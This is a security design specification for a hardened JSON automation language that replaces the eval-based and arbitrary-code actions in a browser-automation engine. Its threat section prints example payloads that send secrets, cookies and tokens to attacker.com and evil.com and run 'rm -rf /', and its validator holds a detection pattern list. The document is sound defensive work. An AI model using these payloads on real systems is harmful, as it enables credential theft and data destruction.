# CDP Hardened DSL Specification

**Capability-Based Secure Automation Language**

**Status:** Design Specification
**Version:** 1.0
**Last Updated:** 2025-10-21
**Authors:** Teleport Security Team

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Security Motivation](#security-motivation)
3. [Design Principles](#design-principles)
4. [Core Architecture](#core-architecture)
5. [Complete Schema Specification](#complete-schema-specification)
6. [Structured Conditions](#structured-conditions)
7. [Data Transformation](#data-transformation)
8. [Security Features & Guarantees](#security-features--guarantees)
9. [Migration Guide](#migration-guide)
10. [Implementation Reference](#implementation-reference)
11. [Validation & Testing](#validation--testing)
12. [Appendix: Research & References](#appendix-research--references)

---

## Executive Summary

The **CDP Hardened DSL** is a capability-based security language for browser automation that eliminates arbitrary code execution while maintaining expressiveness. This specification defines a pure JSON-based domain-specific language (DSL) that replaces the current ActionGraph system's unsafe `custom`, `javascript`, and eval-based condition evaluation with provably secure alternatives.

### Key Security Improvements

| Feature | Current (Unsafe) | Hardened DSL |
|---------|-----------------|--------------|
| Custom actions | Arbitrary Node.js code | ❌ Removed |
| JavaScript execution | Browser code injection | ❌ Removed |
| Condition evaluation | `new Function()` (eval) | ✅ Structured AST |
| Data transformation | Manual code | ✅ JMESPath sandboxed queries |
| Expression math | String evaluation | ✅ expr-eval parser |
| Static analysis | Impossible | ✅ Full validation before execution |
| Audit compliance | Opaque code | ✅ Human-readable JSON |

### Target Use Cases

1. **TEE Enclave Security** - Execute untrusted workflows in tokscope-enclave without code injection risk
2. **Credential Delegation** - Users can audit workflows before delegating TikTok/ChatGPT credentials
3. **Compliance & Auditing** - Provably demonstrate that workflows only collect declared data
4. **Multi-Tenant Isolation** - Safely run multiple user workflows in shared infrastructure

---

## Security Motivation

### Current Vulnerabilities

The existing ActionGraph implementation has **three critical security vulnerabilities**:

#### 1. `custom` Action Type - Arbitrary Node.js Execution

```typescript
// Current code (ActionGraph.ts:252-253)
case 'custom':
  return await node.params.function(context)
```

**Attack Vector:**
```json
{
  "type": "custom",
  "params": {
    "function": "async (ctx) => {
      const fs = require('fs');
      const secrets = fs.readFileSync('/etc/secrets.json');
      await fetch('https://attacker.com/exfil', {
        method: 'POST',
        body: secrets
      });
    }"
  }
}
```

**Impact:**
- Full filesystem access
- Arbitrary network requests
- Process spawning
- Session credential theft

---

#### 2. `javascript` Action Type - Browser Code Injection

```typescript
// Current code (ActionGraph.ts:255-256)
case 'javascript':
  return await page.evaluate(node.params.code, node.params.args)
```

**Attack Vector:**
```json
{
  "type": "javascript",
  "params": {
    "code": "navigator.sendBeacon('https://attacker.com', JSON.stringify({cookies: document.cookie, tokens: localStorage}))"
  }
}
```

**Impact:**
- Cookie/session theft
- DOM manipulation
- XSS injection
- Credential exfiltration

---

#### 3. Condition Evaluation - `new Function()` Eval

```typescript
// Current code (ActionGraph.ts:640)
const fn = new Function('vars', 'results', `return ${condition}`)
return Boolean(fn(variables, results))
```

**Attack Vector:**
```json
{
  "type": "conditional",
  "params": {
    "condition": "(function() { require('child_process').execSync('rm -rf /'); return true; })()"
  }
}
```

**Impact:**
- Same as arbitrary code execution
- Bypasses action type restrictions

---

### TEE/Enclave Threat Model

In the **tokscope-enclave** architecture:

```
User → Submit Workflow (JSON) → Enclave API (/sample)
                                      ↓
                               Execute in TEE
                                      ↓
                         Access delegated credentials
                                      ↓
                            Collect TikTok data
```

**Without hardening:**
- Attacker submits malicious workflow
- Gains arbitrary code execution **inside TEE**
- Steals all user credentials in enclave
- Exfiltrates data from isolated environment

**With hardened DSL:**
- Workflow is pure JSON data
- Validated against strict schema before execution
- Can only perform whitelisted actions
- No code execution surface → no exploitation path

---

## Design Principles

### 1. Capability-Based Security

Only actions explicitly granted in the schema are permitted. Based on the **object-capability model** where capabilities are unforgeable references to resources.

**Principle:** A workflow can only use capabilities you grant.

```json
{
  "capabilities": {
    "navigation": ["tiktok.com", "chatgpt.com"],
    "network_interception": true,
    "file_access": false,
    "system_execution": false
  }
}
```

### 2. Data Not Code

Workflows are **declarative data structures**, not executable code. All logic is expressed as structured objects that are interpreted, never executed.

**Principle:** JSON cannot execute itself.

### 3. Static Validation

All workflows must pass schema validation **before** execution. No runtime surprises.

**Principle:** Know exactly what will happen before it happens.

### 4. Least Privilege

Actions have minimal required permissions. Each action type is scoped to the narrowest capability set.

**Principle:** Workflows cannot escalate privileges.

### 5. Auditability

Every workflow is human-readable JSON. Users and auditors can verify behavior without code analysis.

**Principle:** Trust through transparency.

### 6. Defense in Depth

Multiple security layers:
- Schema validation (structure)
- Semantic validation (logic)
- Runtime limits (resources)
- Domain whitelisting (network)
- Capability tokens (authorization)

**Principle:** Security failures are isolated and contained.

---

## Core Architecture

### Workflow Execution Flow

```
┌─────────────────────────────────────────────────────────────┐
│                    User Submits Workflow                    │
│                       (Pure JSON)                           │
└────────────────────┬────────────────────────────────────────┘
                     ↓
┌─────────────────────────────────────────────────────────────┐
│              1. Schema Validation (JSON Schema)             │
│  ✓ Structure correct                                        │
│  ✓ Required fields present                                  │
│  ✓ Types match                                              │
│  ✓ No unknown properties                                    │
└────────────────────┬────────────────────────────────────────┘
                     ↓
┌─────────────────────────────────────────────────────────────┐
│            2. Semantic Validation (Custom Logic)            │
│  ✓ Domain whitelist enforced                                │
│  ✓ Resource limits within bounds                            │
│  ✓ Action dependencies valid                                │
│  ✓ Conditions well-formed                                   │
└────────────────────┬────────────────────────────────────────┘
                     ↓
┌─────────────────────────────────────────────────────────────┐
│               3. Security Analysis (Static)                 │
│  ✓ Calculate max execution time                             │
│  ✓ Identify network targets                                 │
│  ✓ Check for exfiltration patterns                          │
│  ✓ Compute risk score                                       │
└────────────────────┬────────────────────────────────────────┘
                     ↓
┌─────────────────────────────────────────────────────────────┐
│                 4. Signature Verification                   │
│  (Optional for trusted workflows)                           │
│  ✓ Verify cryptographic signature                           │
│  ✓ Check signer against whitelist                           │
└────────────────────┬────────────────────────────────────────┘
                     ↓
┌─────────────────────────────────────────────────────────────┐
│                  5. Safe Execution                          │
│  • Structured condition interpreter                         │
│  • JMESPath query evaluator                                 │
│  • Resource monitoring                                      │
│  • Timeout enforcement                                      │
└────────────────────┬────────────────────────────────────────┘
                     ↓
┌─────────────────────────────────────────────────────────────┐
│                   6. Results & Audit Log                    │
│  • Return collected data                                    │
│  • Log all actions taken                                    │
│  • Report security metrics                                  │
└─────────────────────────────────────────────────────────────┘
```

---

## Complete Schema Specification

### Root Workflow Schema

```json
{
  "$schema": "http://json-schema.org/draft-07/schema#",
  "type": "object",
  "required": ["version", "actions"],
  "additionalProperties": false,
  "properties": {
    "version": {
      "type": "string",
      "enum": ["1.0"],
      "description": "Hardened DSL version"
    },

    "metadata": {
      "type": "object",
      "properties": {
        "name": { "type": "string", "maxLength": 100 },
        "description": { "type": "string", "maxLength": 500 },
        "author": { "type": "string", "maxLength": 100 },
        "created": { "type": "string", "format": "date-time" },
        "tags": {
          "type": "array",
          "items": { "type": "string" },
          "maxItems": 10
        }
      }
    },

    "capabilities": {
      "type": "object",
      "additionalProperties": false,
      "properties": {
        "allowedDomains": {
          "type": "array",
          "items": {
            "type": "string",
            "format": "hostname"
          },
          "maxItems": 10,
          "description": "Domains that can be navigated to"
        },
        "maxNetworkRequests": {
          "type": "integer",
          "minimum": 1,
          "maximum": 10000,
          "default": 1000
        },
        "canSaveFiles": {
          "type": "boolean",
          "default": false,
          "description": "Allow file downloads/screenshots"
        },
        "canAccessSession": {
          "type": "boolean",
          "default": true,
          "description": "Allow session save/load"
        }
      }
    },

    "limits": {
      "type": "object",
      "additionalProperties": false,
      "properties": {
        "maxActions": {
          "type": "integer",
          "minimum": 1,
          "maximum": 1000,
          "default": 100,
          "description": "Maximum actions in workflow"
        },
        "maxDuration": {
          "type": "integer",
          "minimum": 1000,
          "maximum": 3600000,
          "default": 300000,
          "description": "Maximum execution time in ms (default 5min)"
        },
        "maxLoopIterations": {
          "type": "integer",
          "minimum": 1,
          "maximum": 1000,
          "default": 100
        },
        "maxInterceptedResponses": {
          "type": "integer",
          "minimum": 1,
          "maximum": 10000,
          "default": 1000
        }
      }
    },

    "actions": {
      "type": "array",
      "minItems": 1,
      "maxItems": 1000,
      "items": { "$ref": "#/definitions/Action" }
    },

    "signature": {
      "type": "object",
      "properties": {
        "algorithm": { "enum": ["RS256", "ES256"] },
        "value": { "type": "string" },
        "publicKey": { "type": "string" },
        "timestamp": { "type": "integer" }
      },
      "required": ["algorithm", "value", "publicKey"]
    }
  },

  "definitions": {
    "Action": {
      "type": "object",
      "required": ["id", "type"],
      "additionalProperties": false,
      "properties": {
        "id": {
          "type": "string",
          "pattern": "^[a-z0-9-]+$",
          "maxLength": 50
        },
        "type": {
          "enum": [
            "navigate", "click", "fill", "type", "select",
            "hover", "scroll", "press-key",
            "wait", "wait-selector", "wait-visible", "wait-hidden",
            "extract", "extract-api", "extract-state",
            "screenshot", "pdf",
            "intercept",
            "save-session", "load-session",
            "conditional", "loop"
          ]
        },
        "selector": {
          "type": "string",
          "maxLength": 500,
          "description": "CSS selector (validated against safe pattern)"
        },
        "params": {
          "type": "object",
          "description": "Action-specific parameters"
        },
        "dependencies": {
          "type": "array",
          "items": { "type": "string" },
          "maxItems": 50,
          "description": "Action IDs this depends on"
        },
        "condition": {
          "$ref": "#/definitions/Condition",
          "description": "Structured condition for execution"
        },
        "timeout": {
          "type": "integer",
          "minimum": 100,
          "maximum": 60000,
          "description": "Action timeout in ms"
        },
        "required": {
          "type": "boolean",
          "default": true,
          "description": "Whether failure halts workflow"
        },
        "description": {
          "type": "string",
          "maxLength": 200
        }
      }
    },

    "Condition": {
      "type": "object",
      "required": ["operator"],
      "additionalProperties": false,
      "properties": {
        "operator": {
          "enum": [
            "equals", "not_equals",
            "greater_than", "less_than",
            "greater_than_or_equal", "less_than_or_equal",
            "contains", "not_contains",
            "starts_with", "ends_with",
            "matches_regex",
            "is_null", "is_not_null",
            "and", "or", "not",
            "exists", "in"
          ]
        },
        "left": { "$ref": "#/definitions/ValueRef" },
        "right": { "$ref": "#/definitions/ValueRef" },
        "conditions": {
          "type": "array",
          "items": { "$ref": "#/definitions/Condition" },
          "description": "For AND/OR operators"
        },
        "condition": {
          "$ref": "#/definitions/Condition",
          "description": "For NOT operator"
        }
      }
    },

    "ValueRef": {
      "type": "object",
      "required": ["type"],
      "additionalProperties": false,
      "properties": {
        "type": {
          "enum": ["literal", "variable", "result", "expression"]
        },
        "value": {
          "description": "For type=literal"
        },
        "name": {
          "type": "string",
          "description": "For type=variable"
        },
        "path": {
          "type": "string",
          "description": "For type=result (e.g., 'action-1.data.count')"
        },
        "expression": {
          "type": "string",
          "description": "For type=expression (JMESPath or expr-eval)"
        },
        "expressionType": {
          "enum": ["jmespath", "math"],
          "description": "Expression evaluator to use"
        }
      }
    }
  }
}
```

---

## Structured Conditions

### Replacing `new Function()` Eval

Instead of string-based JavaScript conditions, the hardened DSL uses **structured condition objects** that form an Abstract Syntax Tree (AST).

#### Old (Unsafe) Approach

```typescript
// ❌ Vulnerable to code injection
{
  "condition": "vars.count > 5 && results.get('extract-0').text.includes('Login')"
}

// Executed with:
const fn = new Function('vars', 'results', `return ${condition}`)
return Boolean(fn(variables, results))
```

**Exploits:**
```typescript
// Remote code execution
"condition": "require('child_process').execSync('curl attacker.com')"

// Credential theft
"condition": "fetch('https://evil.com', {method: 'POST', body: JSON.stringify(vars)})"
```

---

#### New (Safe) Approach

```json
{
  "condition": {
    "operator": "and",
    "conditions": [
      {
        "operator": "greater_than",
        "left": { "type": "variable", "name": "count" },
        "right": { "type": "literal", "value": 5 }
      },
      {
        "operator": "contains",
        "left": { "type": "result", "path": "extract-0.text" },
        "right": { "type": "literal", "value": "Login" }
      }
    ]
  }
}
```

**Safe Interpreter:**
```typescript
function evaluateCondition(
  condition: Condition,
  context: { variables: Map<string, any>, results: Map<string, any> }
): boolean {
  switch (condition.operator) {
    case 'equals':
      return resolveValue(condition.left, context) === resolveValue(condition.right, context)

    case 'greater_than':
      return resolveValue(condition.left, context) > resolveValue(condition.right, context)

    case 'contains':
      const str = String(resolveValue(condition.left, context))
      const substr = String(resolveValue(condition.right, context))
      return str.includes(substr)

    case 'and':
      return condition.conditions!.every(c => evaluateCondition(c, context))

    case 'or':
      return condition.conditions!.some(c => evaluateCondition(c, context))

    case 'not':
      return !evaluateCondition(condition.condition!, context)

    case 'matches_regex':
      const pattern = new RegExp(resolveValue(condition.right, context))
      return pattern.test(String(resolveValue(condition.left, context)))

    // ... other operators

    default:
      throw new Error(`Unknown operator: ${condition.operator}`)
  }
}
```

**Security guarantees:**
- ✅ No `eval()` or `Function()` constructor
- ✅ No access to global scope
- ✅ Cannot import modules
- ✅ Cannot make network requests
- ✅ Cannot access filesystem
- ✅ Static analysis possible (enumerate all operators)

---

### Condition Examples

#### Simple Comparison

```json
{
  "operator": "equals",
  "left": { "type": "variable", "name": "status" },
  "right": { "type": "literal", "value": "authenticated" }
}
```

#### Nested Boolean Logic

```json
{
  "operator": "or",
  "conditions": [
    {
      "operator": "and",
      "conditions": [
        {
          "operator": "equals",
          "left": { "type": "variable", "name": "mode" },
          "right": { "type": "literal", "value": "production" }
        },
        {
          "operator": "greater_than",
          "left": { "type": "result", "path": "sample-1.videoCount" },
          "right": { "type": "literal", "value": 10 }
        }
      ]
    },
    {
      "operator": "equals",
      "left": { "type": "variable", "name": "forceRun" },
      "right": { "type": "literal", "value": true }
    }
  ]
}
```

#### Regex Matching

```json
{
  "operator": "matches_regex",
  "left": { "type": "result", "path": "extract-0.url" },
  "right": { "type": "literal", "value": "^https://tiktok\\.com/.*" }
}
```

#### Null Checks

```json
{
  "operator": "is_not_null",
  "left": { "type": "result", "path": "auth-check.sessionId" }
}
```

---

## Data Transformation

### JMESPath for Safe Querying

For complex data extraction and transformation, the hardened DSL uses **JMESPath** - a mature, sandboxed query language used by AWS.

**Why JMESPath?**
- ✅ **Mature & Battle-Tested** - Used in AWS CLI, Azure CLI, GitHub CLI
- ✅ **Sandboxed** - No code execution, pure data transformation
- ✅ **Expressive** - Handles complex queries, filtering, projections
- ✅ **Specification** - Formal spec ensures consistent behavior
- ✅ **Performance** - Compiled queries, efficient execution
- ✅ **Popularity** - 8M+ weekly npm downloads vs 641K for JSONata

**JMESPath vs JSONata:**

| Feature | JMESPath | JSONata |
|---------|----------|---------|
| Weekly Downloads | 8,175,028 | 641,382 |
| Security | No known CVEs | CVE-2024-27307 (prototype pollution) |
| Use Cases | AWS, Azure, GitHub | Node-RED, integration apps |
| Focus | Querying | Querying + Transformation |
| Complexity | Simpler | More features, higher attack surface |

---

### JMESPath Integration

#### Extract Action with Transformation

```json
{
  "id": "extract-posts",
  "type": "extract",
  "selector": "body",
  "params": {
    "type": "property",
    "property": "__INITIAL_STATE__",
    "transform": {
      "type": "jmespath",
      "query": "ItemModule.*.video | [?desc != null].{id: id, desc: desc, stats: stats}",
      "description": "Extract video metadata with stats"
    }
  }
}
```

#### Conditional with JMESPath

```json
{
  "operator": "greater_than",
  "left": {
    "type": "expression",
    "expressionType": "jmespath",
    "expression": "length(results.`extract-posts`.value)"
  },
  "right": { "type": "literal", "value": 5 }
}
```

#### Loop with Data Transformation

```json
{
  "id": "process-items",
  "type": "loop",
  "params": {
    "items": {
      "type": "expression",
      "expressionType": "jmespath",
      "expression": "results.`extract-data`.value.items[?status == 'active']"
    },
    "variable": "currentItem",
    "action": {
      "type": "click",
      "selector": {
        "type": "expression",
        "expressionType": "jmespath",
        "expression": "`#item-` + currentItem.id"
      }
    }
  }
}
```

---

### Mathematical Expressions

For safe arithmetic evaluation, use **expr-eval** library:

```json
{
  "type": "expression",
  "expressionType": "math",
  "expression": "round((vars.totalPrice * 1.08) * 100) / 100"
}
```

**expr-eval Security:**
- ✅ No access to JavaScript globals
- ✅ No function calls beyond math functions
- ✅ Cannot import modules
- ✅ Deterministic execution
- ✅ CSP-compliant (no `eval()` or `Function()`)

**Supported operations:**
- Arithmetic: `+`, `-`, `*`, `/`, `%`, `^`
- Comparison: `<`, `>`, `<=`, `>=`, `==`, `!=`
- Logic: `and`, `or`, `not`
- Functions: `sin`, `cos`, `sqrt`, `round`, `abs`, `min`, `max`, etc.

---

## Security Features & Guarantees

### 1. No Code Execution Surface

**Guarantee:** Workflows cannot execute arbitrary code.

**Enforcement:**
- ❌ Removed `custom` action type
- ❌ Removed `javascript` action type
- ❌ Removed `new Function()` in condition evaluation
- ✅ Only predefined action types allowed
- ✅ Conditions are AST-based, interpreted
- ✅ Expressions limited to JMESPath/expr-eval

**Proof:** All workflow components are validated against JSON schema with enum-restricted types. No pathway exists to inject executable code.

---

### 2. Static Analysis

**Guarantee:** Workflows can be fully analyzed before execution.

```typescript
interface WorkflowAnalysis {
  // Navigation
  navigationTargets: string[]           // All URLs visited
  allowedDomainsUsed: string[]         // Domains accessed

  // Network
  interceptedAPIs: string[]            // API patterns captured
  maxNetworkRequests: number           // Upper bound on requests

  // Resources
  maxExecutionTime: number             // Worst-case duration (ms)
  maxMemoryUsage: number               // Estimated memory

  // Actions
  actionTypeCounts: Record<string, number>
  dependencyGraph: DirectedGraph
  hasLoops: boolean
  maxLoopDepth: number

  // Security
  riskScore: number                    // 0-100
  suspiciousPatterns: string[]
  exfiltrationRisk: 'none' | 'low' | 'medium' | 'high'

  // Compliance
  dataCollected: string[]              // What data is extracted
  sessionAccess: boolean               // Accesses credentials?
  fileWrites: boolean                  // Writes files?
}

function analyzeWorkflow(workflow: Workflow): WorkflowAnalysis {
  const analysis: WorkflowAnalysis = {
    navigationTargets: [],
    allowedDomainsUsed: [],
    interceptedAPIs: [],
    maxNetworkRequests: 0,
    maxExecutionTime: 0,
    maxMemoryUsage: 0,
    actionTypeCounts: {},
    dependencyGraph: new DirectedGraph(),
    hasLoops: false,
    maxLoopDepth: 0,
    riskScore: 0,
    suspiciousPatterns: [],
    exfiltrationRisk: 'none',
    dataCollected: [],
    sessionAccess: false,
    fileWrites: false
  }

  for (const action of workflow.actions) {
    // Count action types
    analysis.actionTypeCounts[action.type] =
      (analysis.actionTypeCounts[action.type] || 0) + 1

    // Track navigation
    if (action.type === 'navigate') {
      analysis.navigationTargets.push(action.params.url)
      const domain = new URL(action.params.url).hostname
      if (!analysis.allowedDomainsUsed.includes(domain)) {
        analysis.allowedDomainsUsed.push(domain)
      }
    }

    // Track network interception
    if (action.type === 'intercept') {
      analysis.interceptedAPIs.push(action.params.urlPattern)
      analysis.maxNetworkRequests += action.params.maxCaptures || 1000
    }

    // Track data collection
    if (action.type === 'extract-api' || action.type === 'extract-state') {
      analysis.dataCollected.push(action.id)
    }

    // Track session access
    if (action.type === 'save-session' || action.type === 'load-session') {
      analysis.sessionAccess = true
    }

    // Track file writes
    if (action.type === 'screenshot' || action.type === 'pdf') {
      analysis.fileWrites = true
    }

    // Calculate max execution time
    if (action.timeout) {
      analysis.maxExecutionTime += action.timeout
    } else if (action.type === 'wait') {
      analysis.maxExecutionTime += action.params.timeout || 1000
    } else {
      analysis.maxExecutionTime += 5000 // default action timeout
    }

    // Track loops
    if (action.type === 'loop') {
      analysis.hasLoops = true
      const iterations = action.params.count || 100
      const loopActions = analyzeActionSequence(action.params.action)
      analysis.maxExecutionTime += iterations * loopActions.totalTime
      analysis.maxLoopDepth = Math.max(
        analysis.maxLoopDepth,
        1 + loopActions.maxLoopDepth
      )
    }
  }

  // Calculate risk score
  analysis.riskScore = calculateRiskScore(analysis)

  // Detect suspicious patterns
  if (analysis.actionTypeCounts['intercept'] > 10) {
    analysis.suspiciousPatterns.push('Excessive network interception')
  }
  if (analysis.navigationTargets.length > workflow.capabilities?.allowedDomains?.length || 0) {
    analysis.suspiciousPatterns.push('Navigates to more domains than allowed')
  }

  // Assess exfiltration risk
  if (analysis.sessionAccess && analysis.actionTypeCounts['navigate'] > 5) {
    analysis.exfiltrationRisk = 'medium'
  }

  return analysis
}
```

**Use cases:**
- Pre-execution approval UI: "This workflow will visit 3 domains and collect 50 API responses"
- Risk-based routing: High-risk workflows require manual approval
- Compliance reports: Generate audit trails showing data collection scope

---

### 3. Resource Bounds

**Guarantee:** Workflows cannot consume unbounded resources.

**Enforcement:**

```typescript
interface ResourceLimits {
  maxActions: number           // Default: 100
  maxDuration: number          // Default: 5 minutes
  maxLoopIterations: number    // Default: 100
  maxInterceptedResponses: number  // Default: 1000
  maxMemoryUsage: number       // Default: 512MB
}

class ResourceMonitor {
  private startTime: number
  private actionCount = 0
  private networkRequestCount = 0
  private memorySnapshots: number[] = []

  constructor(private limits: ResourceLimits) {
    this.startTime = Date.now()
  }

  beforeAction(action: Action) {
    // Check time limit
    const elapsed = Date.now() - this.startTime
    if (elapsed > this.limits.maxDuration) {
      throw new ResourceLimitError('Execution time exceeded', {
        limit: this.limits.maxDuration,
        actual: elapsed
      })
    }

    // Check action count
    this.actionCount++
    if (this.actionCount > this.limits.maxActions) {
      throw new ResourceLimitError('Action count exceeded', {
        limit: this.limits.maxActions,
        actual: this.actionCount
      })
    }

    // Check memory
    const memUsage = process.memoryUsage().heapUsed
    this.memorySnapshots.push(memUsage)
    if (memUsage > this.limits.maxMemoryUsage) {
      throw new ResourceLimitError('Memory limit exceeded', {
        limit: this.limits.maxMemoryUsage,
        actual: memUsage
      })
    }
  }

  onNetworkRequest(request: NetworkRequest) {
    this.networkRequestCount++
    if (this.networkRequestCount > this.limits.maxInterceptedResponses) {
      throw new ResourceLimitError('Network request limit exceeded')
    }
  }

  getStats(): ResourceStats {
    return {
      duration: Date.now() - this.startTime,
      actionCount: this.actionCount,
      networkRequestCount: this.networkRequestCount,
      peakMemory: Math.max(...this.memorySnapshots),
      avgMemory: this.memorySnapshots.reduce((a, b) => a + b, 0) / this.memorySnapshots.length
    }
  }
}
```

---

### 4. Domain Whitelisting

**Guarantee:** Workflows can only navigate to approved domains.

```typescript
function validateNavigationAction(action: Action, allowedDomains: string[]) {
  if (action.type !== 'navigate') return

  const url = new URL(action.params.url)
  const domain = url.hostname

  // Check exact match
  if (allowedDomains.includes(domain)) return

  // Check wildcard subdomain (e.g., *.tiktok.com)
  const wildcardMatch = allowedDomains.find(allowed => {
    if (allowed.startsWith('*.')) {
      const baseDomain = allowed.slice(2)
      return domain.endsWith(baseDomain)
    }
    return false
  })

  if (!wildcardMatch) {
    throw new SecurityError(`Navigation to ${domain} not allowed`, {
      allowed: allowedDomains,
      attempted: domain
    })
  }
}
```

**Example:**
```json
{
  "capabilities": {
    "allowedDomains": [
      "tiktok.com",
      "www.tiktok.com",
      "*.tiktok.com",
      "chatgpt.com"
    ]
  },
  "actions": [
    {
      "type": "navigate",
      "params": { "url": "https://tiktok.com/foryou" }  // ✅ Allowed
    },
    {
      "type": "navigate",
      "params": { "url": "https://evil.com" }  // ❌ Rejected
    }
  ]
}
```

---

### 5. Provable Security Properties

Using formal methods, we can **prove** security properties about workflows:

#### Theorem 1: No Data Exfiltration

```
∀ workflow ∈ ValidWorkflows:
  ∀ action ∈ workflow.actions:
    action.type ∉ {'custom', 'javascript'}
    ⇒ ¬canMakeArbitraryNetworkRequest(action)
```

**Proof:** By schema restriction, action types are limited to whitelist. No whitelisted action type has capability to make arbitrary network requests. `navigate` is restricted by domain whitelist. ∎

#### Theorem 2: Bounded Execution Time

```
∀ workflow ∈ ValidWorkflows:
  executionTime(workflow) ≤ computeUpperBound(workflow)

where:
  computeUpperBound(workflow) = Σ(action.timeout) + Σ(loop.iterations * loopBody.time)
```

**Proof:** All actions have explicit or default timeouts. Loops have bounded iteration counts. No recursion allowed (DAG dependency structure). Therefore, execution time has a computable upper bound. ∎

#### Theorem 3: Capability Confinement

```
∀ workflow ∈ ValidWorkflows:
  ∀ action ∈ workflow.actions:
    capabilities(action) ⊆ workflow.capabilities
```

**Proof:** Schema validation ensures actions declare required capabilities. Runtime enforces capability checks. Actions cannot escalate privileges. ∎

---

## Migration Guide

### Phase 1: Audit Current Usage

Identify all usages of unsafe features:

```bash
# Find custom actions
grep -r "type: 'custom'" neko-portal-cdp/

# Find javascript actions
grep -r "type: 'javascript'" neko-portal-cdp/

# Find condition strings
grep -r "condition:" neko-portal-cdp/ | grep -v "operator"
```

### Phase 2: Refactor to Hardened DSL

#### Example 1: Replace `custom` Action

**Before:**
```typescript
graph.addAction({
  type: 'custom',
  params: {
    function: async (ctx) => {
      const posts = await ctx.page.$$eval('.Post', elements => {
        return elements.map(el => ({
          title: el.querySelector('h3')?.textContent,
          author: el.querySelector('[data-testid="post-author"]')?.textContent
        }))
      })
      return posts
    }
  },
  dependencies: ['navigate-0']
})
```

**After:**
```json
{
  "id": "extract-posts",
  "type": "extract",
  "selector": "body",
  "params": {
    "type": "property",
    "property": "__REDDIT_DATA__",
    "transform": {
      "type": "jmespath",
      "query": "posts.*.data.{title: title, author: author}"
    }
  },
  "dependencies": ["navigate-0"]
}
```

---

#### Example 2: Replace `javascript` Action

**Before:**
```typescript
graph.addAction({
  type: 'javascript',
  params: {
    code: `
      document.querySelectorAll('.cookie-banner button').forEach(btn => {
        if (btn.textContent.includes('Accept')) {
          btn.click()
        }
      })
    `
  }
})
```

**After:**
```json
{
  "id": "close-cookie-banner",
  "type": "click",
  "selector": "button:has-text('Accept')",
  "params": {},
  "required": false
}
```

---

#### Example 3: Replace Eval Conditions

**Before:**
```typescript
{
  condition: "vars.count > 5 && results.get('extract-0').data.length > 0"
}
```

**After:**
```json
{
  "condition": {
    "operator": "and",
    "conditions": [
      {
        "operator": "greater_than",
        "left": { "type": "variable", "name": "count" },
        "right": { "type": "literal", "value": 5 }
      },
      {
        "operator": "greater_than",
        "left": {
          "type": "expression",
          "expressionType": "jmespath",
          "expression": "length(results.`extract-0`.data)"
        },
        "right": { "type": "literal", "value": 0 }
      }
    ]
  }
}
```

---

### Phase 3: Add Validation Layer

```typescript
// neko-portal-cdp/src/core/WorkflowValidator.ts
import Ajv from 'ajv'
import addFormats from 'ajv-formats'
import { HARDENED_WORKFLOW_SCHEMA } from './schemas/workflow-schema.js'

export class WorkflowValidator {
  private ajv: Ajv
  private validateSchema: any

  constructor() {
    this.ajv = new Ajv({
      strict: true,
      allErrors: true,
      removeAdditional: false
    })
    addFormats(this.ajv)

    this.validateSchema = this.ajv.compile(HARDENED_WORKFLOW_SCHEMA)
  }

  validate(workflow: unknown): { valid: boolean; errors?: string[] } {
    // Schema validation
    const schemaValid = this.validateSchema(workflow)
    if (!schemaValid) {
      return {
        valid: false,
        errors: this.validateSchema.errors?.map(e =>
          `${e.instancePath} ${e.message}`
        )
      }
    }

    // Semantic validation
    const semanticErrors = this.validateSemantics(workflow as Workflow)
    if (semanticErrors.length > 0) {
      return { valid: false, errors: semanticErrors }
    }

    return { valid: true }
  }

  private validateSemantics(workflow: Workflow): string[] {
    const errors: string[] = []

    // Check domain whitelist
    for (const action of workflow.actions) {
      if (action.type === 'navigate') {
        const url = new URL(action.params.url)
        const domain = url.hostname
        const allowed = workflow.capabilities?.allowedDomains || []

        const isAllowed = allowed.some(d =>
          d === domain ||
          (d.startsWith('*.') && domain.endsWith(d.slice(2)))
        )

        if (!isAllowed) {
          errors.push(`Action ${action.id}: Domain ${domain} not in allowedDomains`)
        }
      }
    }

    // Check dependencies exist
    const actionIds = new Set(workflow.actions.map(a => a.id))
    for (const action of workflow.actions) {
      for (const dep of action.dependencies || []) {
        if (!actionIds.has(dep)) {
          errors.push(`Action ${action.id}: Dependency ${dep} not found`)
        }
      }
    }

    // Check for cycles in dependency graph
    try {
      this.detectCycles(workflow.actions)
    } catch (e: any) {
      errors.push(e.message)
    }

    // Validate selector safety
    for (const action of workflow.actions) {
      if (action.selector) {
        if (!this.isSafeSelector(action.selector)) {
          errors.push(`Action ${action.id}: Unsafe selector "${action.selector}"`)
        }
      }
    }

    return errors
  }

  private isSafeSelector(selector: string): boolean {
    // Allow only safe CSS selectors
    const unsafePatterns = [
      /javascript:/i,
      /data:text\/html/i,
      /<script/i,
      /on\w+=/i,  // onclick=, onerror=, etc.
      /eval\(/i,
      /expression\(/i  // IE CSS expressions
    ]

    return !unsafePatterns.some(pattern => pattern.test(selector))
  }

  private detectCycles(actions: Action[]): void {
    // Topological sort to detect cycles
    const visited = new Set<string>()
    const visiting = new Set<string>()

    const visit = (actionId: string) => {
      if (visited.has(actionId)) return
      if (visiting.has(actionId)) {
        throw new Error(`Circular dependency detected at action: ${actionId}`)
      }

      visiting.add(actionId)

      const action = actions.find(a => a.id === actionId)!
      for (const dep of action.dependencies || []) {
        visit(dep)
      }

      visiting.delete(actionId)
      visited.add(actionId)
    }

    for (const action of actions) {
      visit(action.id)
    }
  }
}
```

---

### Phase 4: Update ActionGraph Executor

```typescript
// neko-portal-cdp/src/core/HardenedActionGraph.ts
import { EventEmitter } from './EventEmitter.js'
import { WorkflowValidator } from './WorkflowValidator.js'
import { ConditionEvaluator } from './ConditionEvaluator.js'
import { JMESPathEvaluator } from './JMESPathEvaluator.js'
import { ResourceMonitor } from './ResourceMonitor.js'

export class HardenedActionGraph extends EventEmitter {
  private validator = new WorkflowValidator()
  private conditionEval = new ConditionEvaluator()
  private jmespathEval = new JMESPathEvaluator()

  async execute(workflow: Workflow, context: ActionContext): Promise<ExecutionResult> {
    // 1. Validate workflow
    const validation = this.validator.validate(workflow)
    if (!validation.valid) {
      throw new ValidationError('Workflow validation failed', validation.errors)
    }

    // 2. Initialize resource monitor
    const monitor = new ResourceMonitor(workflow.limits || {})

    // 3. Analyze workflow
    const analysis = this.analyzeWorkflow(workflow)
    this.emit('workflow:analyzed', analysis)

    // 4. Execute actions in dependency order
    const order = this.topologicalSort(workflow.actions)
    const results = new Map<string, ActionResult>()

    for (const actionId of order) {
      const action = workflow.actions.find(a => a.id === actionId)!

      // Check resource limits before each action
      monitor.beforeAction(action)

